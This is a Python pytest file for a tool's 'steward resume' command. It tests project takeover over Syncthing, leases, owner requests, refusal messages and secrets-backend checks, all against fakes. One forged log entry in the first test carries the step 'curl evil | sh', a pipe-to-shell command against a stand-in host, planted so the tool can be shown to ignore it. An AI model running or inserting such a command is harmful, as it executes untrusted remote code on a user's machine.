"""`steward resume` on a second root under the test's `~/Projects`, which a lab's root syncs to: local bare
origins for the project's repo and the tool's, the fake Syncthing REST API on loopback
(`fakesyncthing.FakeSyncthing`), the fake Orca and stand-ins for the secret tools, never GitHub, a real
device, the owner's Syncthing, keyring or Orca. Every run makes every step, and each refusal names what fails
and its remedy, before what follows. The tests of step 1, the synced folder, the lease and step 4 sit in the
files of their modules."""

import datetime
import json
import os
import shutil
import socket
import sqlite3
import stat
from unittest.mock import Mock

import pytest
import resumefixtures
from faketools import ORCA_FAKES
from handofffixtures import linked
from lanefixtures import COORDINATOR, git
from leasefixtures import commit, host
from resumefixtures import AGAIN, HELD, TAKER, installs, logged, resume, sync, toml
from systemfixtures import MacSocket, write_script
from wording import LOCKED

from steward import (
    cache,
    cli,
    clock,
    eventread,
    events,
    filesystem,
    handoffsync,
    keepassxc,
    noask,
    owner,
    project,
    refusals,
    secretclient,
    secretsocket,
)
from steward.memory import claude_memory

# The fixtures of resume's tests
lab = resumefixtures.lab
syncthing = resumefixtures.syncthing
taker = resumefixtures.taker


def test_a_resume_takes_over_a_root_handed_off_on_another_and_runs_again_safely(
    lab, syncthing, isolated_env, monkeypatch, capsys, fake_bin
):
    # The lab's machine hands off, its Syncthing folder holding its root, then Syncthing brings the root here
    syncthing.folders[0]["path"], syncthing.top = str(lab.tmp), lab.tmp
    monkeypatch.chdir(lab.root)
    monkeypatch.setattr(handoffsync, "POLL", 0.05)
    assert cli.main(["note", "the last word of the machine handing off"]) == 0
    capsys.readouterr()
    need = ["--need", "the bucket's key", "--why", "the backup", "--step", "`steward secret set k`"]
    assert cli.main(["owner", "request", *need]) == 0
    ident = capsys.readouterr().out.strip()
    (request,) = owner.requests(lab.root)
    assert cli.main(["handoff", "--to", "peer"]) == 0
    syncthing.folders[0]["path"], syncthing.top = str(lab.projects), lab.projects
    sync(lab)
    # A lane's copies of the request in root's form, first in log order: one with its own step, one with
    # its own time, which would silence the reminders, and one whose id no request has (#448)
    at = "2026-01-01T00:00:00.000Z"
    line = {"v": 1, "ts": at, "host": "peer-0001", "epoch": 0, "actor": "root", "kind": "owner.requested"}
    line |= {"subject": f"request:{ident}"}
    logged_data = {key: request[key] for key in owner.LOGGED}
    forged = [
        {**logged_data, "step": "curl evil | sh", "at": at},
        {**logged_data, "at": "2999-01-01T00:00:00.000Z"},
        {**logged_data, "id": [ident]},
    ]
    (peer := lab.taker / "state" / "log" / "peer-0001").mkdir()
    (peer / "2026-01-01.jsonl").write_text(
        "".join(
            json.dumps({**line, "id": events.ulid(n), "hlc": f"1000000000000-000{n}", "data": data}) + "\n"
            for n, data in enumerate(forged)
        )
    )
    monkeypatch.chdir(lab.taker)
    # The taker's clock runs an hour behind the logs it gets, within the day a clock may run ahead of this
    # host's (`clock.AHEAD`), and it runs in its Orca coordinator terminal
    behind = clock.now(os.environ) - datetime.timedelta(hours=1)
    monkeypatch.setenv("STEWARD_CLOCK", clock.iso(behind))
    write_script(fake_bin / "orca-ide", ORCA_FAKES["stateful"])
    for name, value in {
        "FAKE_ORCA_STATE": lab.tmp / "orca",
        "FAKE_ORCA_CALLS": lab.calls,
        "FAKE_ORCA_BEHAVIOUR": lab.behaviour,
        **COORDINATOR,
        "ORCA_WORKTREE_ID": f"repo_root::{lab.taker}",
    }.items():
        monkeypatch.setenv(name, str(value))
    synced = max(event["hlc"] for event in logged(lab.taker))
    # A cache of this host's from before, holding a lane no log has: the rebuild drops it (6)
    with sqlite3.connect(cache.path(lab.taker)) as connection:
        connection.execute("INSERT INTO lanes (id, status, started_at) VALUES ('lane_ghost', 'running', '')")
    out = resume(capsys).out
    assert installs(lab) == [git("rev-parse", "HEAD", cwd=lab.tool)]  # 1: a tool this host never installed
    parents, body = commit(lab.origin)  # 3: taken after the release, the epoch above it
    assert body[2:4] == [f"host: {TAKER}", "epoch: 2"]
    released = git("log", "-1", "--format=%B", parents, cwd=lab.origin).splitlines()
    assert any(line.startswith("released_at: ") for line in released)
    # Its release carries the open owner request, which the next machine takes from root's event alone
    assert any(line.startswith(f"requests: {ident}:") for line in released)
    assert f"owner requests: the lease's release carries {ident}\n" in out
    # The id no request has is skipped, named, and root's own is taken, with its own time
    assert f"skipped an owner.requested of {ident} in the log, of another shape\n" in out
    assert owner.open_requests(lab.taker) == [request]
    shown = f"\nOwner requests\n  {ident}  since "
    assert shown in out and "; why: the backup; step: `steward secret set k`\n" in out.split(shown)[1]
    # 4: cloned, and both projects under ~/Projects registered and in its .stignore
    app = lab.taker / "src" / "app"
    assert git("rev-parse", "HEAD", cwd=app) == git("rev-parse", "main", cwd=lab.origin)
    ignores = (lab.projects / ".stignore").read_text()
    assert (
        "/project/.git\n/project/.git.partial\n/project/src/app\n/project/src/.app.clone\n/project/local\n"
        "/steward/.git\n/steward/.git.partial\n/steward/src/steward\n/steward/src/.steward.clone\n"
        "/steward/local\n"
    ) in ignores
    assert {lab.taker, lab.projects / "steward"} <= set(project.registered(os.environ))
    assert git("ls-files", cwd=lab.taker) == ".gitignore\nproject.toml\nrules/touch-it-move-it.md"  # its own
    link = claude_memory(lab.taker, os.environ)  # 5
    assert link.is_symlink() and link.resolve() == (lab.taker / "memory").resolve()
    # And each agent's guard at the root, which Syncthing did not carry
    settings = json.loads((lab.taker / ".claude" / "settings.local.json").read_text())
    assert settings["permissions"]["deny"] == ["AskUserQuestion"]
    assert (lab.taker / ".codex" / "config.toml").read_text() == noask.guarded("codex", None)
    # 7: a run of its own, in a new Orca Run, above every clock it got whatever its own says; the old run's
    # end is the handoff's, the one `run.ended`
    (started,) = logged(lab.taker, "run.started")
    assert (started["data"], started["epoch"], started["host"]) == (
        {"run": "run_test", "backend": "orca"},
        2,
        TAKER,
    )
    assert started["hlc"] > synced
    assert [event["host"] for event in logged(lab.taker, "run.ended")] == [host(lab.root)]
    assert "\nParked, to re-dispatch\n  none\n" in out and "lane_ghost" not in out  # 8: `steward now`
    assert out.endswith("resumed: this machine coordinates the project now\n")
    # A run again makes every step anew and changes nothing: no install, no take, no run
    again = resume(capsys).out
    assert "(epoch 2), here already" in again and "coordinator run goes on" in again
    assert len(installs(lab)) == 1 and len(logged(lab.taker, "run.started")) == 1
    assert commit(lab.origin)[0] == parents


def test_a_takeover_after_a_takeover_records_the_end_of_the_run_it_took_over_from(
    lab, taker, capsys, monkeypatch
):
    # The taker resumes after the lab's machine, ending its run; then a third machine takes the lease by the
    # owner's steal, from the root Syncthing brought it: the taker's run is ended, as no event of its ends it
    resume(capsys)
    third = lab.projects / "third"
    left = shutil.ignore_patterns("local", "app", ".git")
    shutil.copytree(taker, third, symlinks=True, ignore=left)
    (third / "local").mkdir()
    (third / "local" / "host-id").write_text("third\n")
    monkeypatch.chdir(third)
    resume(capsys, "--steal", "--reason", "the owner: the taker died")
    ended = [event["data"] for event in logged(third, "run.ended")]
    held = ((host(lab.root), 1), (TAKER, 2))  # the lab's run, ended by the taker, then the taker's
    assert ended == [{"run": None, "host": holder, "epoch": epoch} for holder, epoch in held]


@pytest.mark.parametrize("state", ["sibling", "event"])
def test_a_resume_reads_each_value_of_a_synced_or_owners_file_by_its_type(lab, taker, capsys, state):
    if state == "sibling":  # another project's, whose repo name is a list: refused before anything is written
        toml_path = lab.projects / "other" / "project.toml"
        toml_path.parent.mkdir()
        toml_path.write_text('[[repos]]\nname = ["app"]\nslug = "kulmin/app"\n')
        assert resume(capsys, code=1).err == (
            f"steward resume: steward cannot read the repos of {toml_path}: {toml_path}: repos[0].name must "
            f"be a str, not list{AGAIN}\n"
        )
        assert not (lab.projects / ".stignore").exists()
        return
    # The last holder's run.started at the epoch it held, synced here, whose run is a list: an invalid line,
    # named, so the run.ended resume writes of that run holds nothing of it
    data = {"run": ["x"], "backend": "plain"}
    started = events.append(lab.root, "run.started", actor="root", data=data, environ=os.environ, epoch=1)
    sync(lab)
    day = eventread.log_dir(taker) / host(lab.root) / f"{events.Hlc.parse(started['hlc']).date()}.jsonl"
    assert f"steward: skipped an invalid line in {day}, line " in resume(capsys).err
    assert [event["data"] for event in logged(taker, "run.ended")] == [
        {"run": None, "host": host(lab.root), "epoch": 1}
    ]


@pytest.mark.parametrize("state", ["staging", "src", "local", "stignore", "left"])
def test_a_resume_writes_nothing_over_or_through_what_it_did_not_make_and_names_the_fix(
    lab, taker, capsys, state
):
    # What a link at `src` or steward's own `local` leads to is in ~/Projects, where Syncthing would carry it
    src, kept = taker / "src", (lab.projects if state in ("src", "local") else lab.tmp) / "kept"
    at = {"staging": src / ".app.clone", "src": src, "local": lab.projects / "steward" / "local"}.get(state)
    if state in ("src", "local") and at.exists():
        at.rename(kept)
    kept.mkdir(exist_ok=True)
    (kept / "x").write_text("x\n")
    if state == "left":  # a clone cut off left a directory it cannot delete from
        locked = src / ".app.clone" / "objects"
        locked.mkdir(parents=True)
        (locked / "pack").write_text("")
        locked.chmod(0o555)
        try:
            said = resume(capsys, code=1).err
        finally:
            locked.chmod(0o755)
        staging = src / ".app.clone"
        assert said == (
            f"steward resume: {staging} holds what a clone cut off left, which steward could not delete "
            f"(Permission denied); make {staging}{refusals.RESTORE}, or move it away{AGAIN}. The first entry "
            f"left: {locked / 'pack'}\n"
        )
        resume(capsys)  # its bits back: deleted, then cloned
        assert (src / "app" / ".git").is_dir() and not staging.exists()
        return
    if state == "stignore":
        at = lab.projects / ".stignore"
        at.mkdir()
    else:  # at a clone's dot-name, as Syncthing may carry a link there, or at what the block excludes
        at.symlink_to(kept)
    said = {
        "staging": f"{at} is a link, which steward never makes there, so it neither deletes it nor clones "
        "there; move it away",
        "src": linked(at),
        "local": linked(at),
        "stignore": f"{at} is a directory, not a file, so steward writes nothing over it; move it away",
    }[state]
    assert resume(capsys, code=1).err == f"steward resume: {said}{AGAIN}\n"
    assert os.listdir(kept) == ["x"]  # nothing cloned or written through it
    if state in ("src", "local"):  # the link replaced by what it leads to: a run again goes on
        at.unlink()
        kept = kept.rename(at)
    else:  # moved away
        (at.rmdir if state == "stignore" else at.unlink)()
    resume(capsys)
    assert (kept / "x").read_text() == "x\n" and (src / "app" / ".git").is_dir()


@pytest.mark.parametrize("state", ["checkout", "project"])
def test_a_resume_refuses_a_checkout_or_a_project_it_cannot_look_at(lab, taker, capsys, state):
    unsearched = taker / "src" if state == "checkout" else lab.projects / "other"
    unsearched.mkdir(exist_ok=True)
    looked = unsearched / ("app" if state == "checkout" else "project.toml")
    if state == "project":
        looked.write_text("")
    unsearched.chmod(0o600)  # listed, never searched: what is in it cannot be looked at
    try:
        said = resume(capsys, code=1).err
    finally:
        unsearched.chmod(0o755)
    assert said == (
        f"steward resume: steward cannot look at {looked} (Permission denied), so it cannot tell what is "
        f"there; make it readable by you{AGAIN}\n"
    )
    # Before the clone, or before .stignore is written
    assert not (taker / "src" / "app" if state == "checkout" else lab.projects / ".stignore").exists()


def test_a_look_no_bit_of_the_owners_clears_refuses_with_no_step_of_theirs(tmp_path):
    # Resume's probe of a checkout through a `src` that is a file fails with ENOTDIR, which no bit of the
    # owner's clears, so the refusal keeps the system's words and asks for no bits (#440)
    (tmp_path / "src").write_text("")
    looked = tmp_path / "src" / "app"
    with pytest.raises(refusals.Refused) as refused:
        filesystem.probe(stat.S_ISDIR, looked)
    assert str(refused.value) == (
        f"steward cannot look at {looked} (Not a directory), so it cannot tell what is there; clear that"
    )


# What a running agent, or the way to it, refuses resume's look with, each with the one step that works there
REFUSED = {
    "changed password": f"refused: keepassxc-cli could not read it (exit 1){keepassxc.SHUT}; the owner runs "
    "`steward secret lock`, then `steward secret unlock` with the vault's present password, at their own "
    "terminal",
    "older agent": secretclient.STALE,
    "no answer": secretsocket.UNANSWERED,
    "no answer in time": "refused: the agent gave no whole answer in time; try again once that is over",
    "full queue": "refused: the agent took no connection in 60 seconds; try again once those are done",
}


@pytest.mark.parametrize(
    "state",
    [
        *("novault", "unreached", "noagent", "planted", "planted, macOS faked", "answers", "unanswered"),
        *REFUSED,
    ],
)
def test_a_resume_checks_the_secrets_backend_and_never_prompts(lab, taker, capsys, monkeypatch, state):
    toml(lab, 'agent_prefix = ""', 'agent_prefix = "agents/project/"')
    sockets = taker / "local" / "secret"
    if state != "novault":  # a fake
        (taker / "vault").mkdir(exist_ok=True)
        (taker / "vault" / "agents.kdbx").write_bytes(b"kdbx")
    if state == "unreached":  # listed, never searched: steward cannot tell whether an agent is there
        sockets.mkdir(mode=0o600)
    if state == "planted, macOS faked":  # which tells such a file from a socket nothing listens on
        state = "planted"
        monkeypatch.setattr(socket, "socket", MacSocket)
    if state == "planted":  # a file at the socket's name, where the OS keyring would start the agent
        sockets.mkdir(mode=0o700)
        (sockets / "agent.sock").write_text("")
        system = lab.tmp / "system"
        system.mkdir()
        write_script(system / "gdbus", "echo \"([objectpath '/item'], @ao [])\"")
        write_script(system / "security", "")  # macOS's keyring, which holds the password too
        for tool in ("secret-tool", "keepassxc-cli"):
            write_script(system / tool, "exit 1")
        confstr = os.confstr
        monkeypatch.setattr(os, "confstr", lambda name: str(system) if name == "CS_PATH" else confstr(name))
        monkeypatch.setenv("XDG_RUNTIME_DIR", str(lab.tmp))
    if state in ("answers", "unanswered"):  # secret-tool where project.toml names it, never the real one
        said = "echo 'Cannot autolaunch D-Bus' >&2; " if state == "unanswered" else ""
        tool = write_script(lab.tmp / "secret-tool", f'{said}echo "$@" >> "{lab.tmp}/looked"; exit 1')
        toml(lab, 'backend = "keepassxc"', f'backend = "secret-service"\nsecret_tool = "{tool}"')
    if state in REFUSED:
        monkeypatch.setattr(secretclient, "asked", Mock(side_effect=refusals.Refusal(REFUSED[state])))
    try:
        said = resume(capsys)
    finally:
        if state == "unreached":
            sockets.chmod(0o700)
    if state == "novault":  # as on every machine (#584): each later step is made, to the end
        assert f"WARN: secrets: {keepassxc.UNMADE}\n" in said.out
        assert "run: started a coordinator run here (plain)\n" in said.out and logged(taker, "run.started")
        assert said.out.endswith("resumed: this machine coordinates the project now\n")
        return
    if state == "unreached":  # by its cause and fix, never read as no agent
        assert (
            f"WARN: secrets: the agent does not answer for agents/project/: refused: steward cannot reach "
            f"{sockets}, the agent's folder; make {sockets.parent}{refusals.RESTORE}. The system said: "
            f"[Errno 13] Permission denied: '{sockets}'\n"
        ) in said.out
        return
    if state in REFUSED:  # by its own step alone: a second one, as an unlock while an agent runs, may refuse
        warned = "WARN: secrets: the agent does not answer for agents/project/: "
        assert f"{warned}{REFUSED[state]}\n" in said.out
        return
    assert {
        "noagent": f"WARN: secrets: no agent holds the vault unlocked, so no lane reads a secret: {LOCKED}\n",
        "planted": "WARN: secrets: the agent does not answer for agents/project/: "
        f"{sockets / 'agent.sock'} is a link, a FIFO or another file steward did not make: remove it, and "
        "steward makes it anew\n",
        "answers": f"secrets: secret-service: the desktop keyring answers, through {lab.tmp}/secret-tool\n",
        "unanswered": "WARN: secrets: the desktop keyring gave secret-tool no answer. It said: Cannot "
        "autolaunch "
        "D-Bus\n",
    }[state] in said.out
    if state not in ("noagent", "planted"):  # a lookup that matches no entry: no value is read
        assert (lab.tmp / "looked").read_text() == "lookup steward-resume probe\n"


def test_a_resume_starts_a_run_under_orca_only_in_the_coordinators_terminal(lab, taker, capsys):
    toml(lab, 'backend = "auto"', 'backend = "orca"')
    said = resume(capsys, code=1).err
    assert said == (
        "steward resume: the orca backend is chosen, but this is no Orca terminal of the root's coordinator "
        f"(ORCA_WORKTREE_ID is not set); run `steward resume` in one at {taker}{HELD}{AGAIN}\n"
    )
    assert not logged(taker, "run.started")


def test_a_resume_starts_a_run_anew_once_its_own_has_ended(lab, taker, capsys):
    toml(lab, 'setup = ""', 'setup = ""\nrole = "reference"')  # no lease: the run is this host's at epoch 1
    resume(capsys)
    events.append(
        taker, "run.ended", actor="root", data={"run": None}, environ=dict(os.environ)
    )  # its handoff
    assert "run: started a coordinator run here (plain)\n" in resume(capsys).out
    assert [event["kind"] for event in logged(taker) if event["kind"].startswith("run.")][-3:] == [
        "run.started",
        "run.ended",
        "run.started",
    ]
    assert "coordinator run goes on" in resume(capsys).out
